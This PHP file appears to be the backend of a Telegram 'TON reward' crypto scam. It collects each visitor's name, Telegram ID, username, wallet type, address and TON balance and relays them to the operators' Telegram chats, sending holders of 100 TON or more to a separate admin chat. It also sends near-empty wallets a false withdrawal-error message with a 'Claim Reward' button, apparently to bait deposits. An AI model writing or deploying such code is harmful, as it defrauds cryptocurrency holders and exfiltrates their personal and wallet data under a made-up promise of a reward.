<?php
$API_TOKEN = '';
$CHAT_ID = '';
$other = '';
$main = '';

// فایل برای ذخیره آدرس‌های ارسال شده
$sent_addresses_file = 'sent_addresses.txt';

function bot($method, $datas = []) {
    global $main;
    $url = "https://api.telegram.org/bot" . $main . "/" . $method;
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $datas);
    $res = curl_exec($ch);
    if (curl_error($ch)) {
        var_dump(curl_error($ch));
    } else {
        return json_decode($res);
    }
}

function sendMessage($chat_id, $text, $reply_markup = null) {
    $data = ['chat_id' => $chat_id, 'text' => $text, 'parse_mode' => 'HTML'];
    if ($reply_markup) {
        $data['reply_markup'] = json_encode($reply_markup);
    }
    return bot('sendMessage', $data);
}

// دریافت داده‌ها
$data = json_decode(file_get_contents('php://input'), true);

// اطلاعات کاربر
$type = $_GET['type'] ?? 'N/A';
$firstname = $_GET['firstname'] ?? 'N/A';
$id = $_GET['id'] ?? 'N/A';
$username = $_GET['username'] ?? 'N/A';
$wallet = $_GET['wallet'] ?? 'N/A';
$platform = $_GET['platform'] ?? 'N/A';
$address = $_GET['address'] ?? 'N/A';
$tonbalance = $_GET['tonbalance'] ?? 0;

$ton = floatval($tonbalance);
$id = $_GET['id'];

// ساخت پیام
$message = "User Info:\n";
$message .= "type: " . $type . "\n";
$message .= "First Name: " . $firstname . "\n";
$message .= "ID: " . $id . "\n";
$message .= "Username: " . $username . "\n";
$message .= "Wallet: " . $wallet . "\n";
$message .= "Platform: " . $platform . "\n";
$message .= "Address: " . $address . "\n";
$message .= "TON Balance: " . $tonbalance . "\n";

// اگر کاربر خاصی بود، ارسال نشود
if ($id == "142816919") {
    exit;
}

// خواندن آدرس‌های ارسال شده از فایل
$sent_addresses = [];
if (file_exists($sent_addresses_file)) {
    $sent_addresses = file($sent_addresses_file, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
    $sent_addresses = array_map('trim', $sent_addresses);
}

// بررسی آیا این آدرس قبلاً ارسال شده است
$is_already_sent = in_array($address, $sent_addresses);

// پیام خطا برای موجودی کم
$error_message = "❗Error\n\nTo withdraw 20 tons, you must have at least 3 tons in your wallet.";

// پیام Claim Reward
$claim_url = "https://t.me/Tonreaward_bot/Ton";

// ساخت دکمه اینلاین برای Claim Reward
$keyboard = [
    'inline_keyboard' => [
        [
            [
                'text' => 'Claim Reward',
                'url' => $claim_url
            ]
        ]
    ]
];

// اگر موجودی TON کمتر یا مساوی 0.1 باشد و قبلاً ارسال نشده باشد
if ($ton <= 0.1 && !$is_already_sent && !empty($address)) {
    // ارسال پیام خطا
    sendMessage($id, $error_message, $keyboard);
    
    // ذخیره آدرس در فایل
    file_put_contents($sent_addresses_file, $address . PHP_EOL, FILE_APPEND | LOCK_EX);
}

// ارسال پیام Claim Reward برای کاربران واجد شرایط

// ارسال اطلاعات به ادمین‌ها
if ($ton >= 100) {
    file_get_contents("https://api.telegram.org/bot$main/sendMessage?chat_id=$CHAT_ID&text=" . urlencode($message));
} else {
    file_get_contents("https://api.telegram.org/bot$API_TOKEN/sendMessage?chat_id=$other&text=" . urlencode($message));
    file_get_contents("https://api.telegram.org/bot$API_TOKEN/sendMessage?chat_id=$CHAT_ID&text=" . urlencode($message));
}

echo "Processing completed.";
?>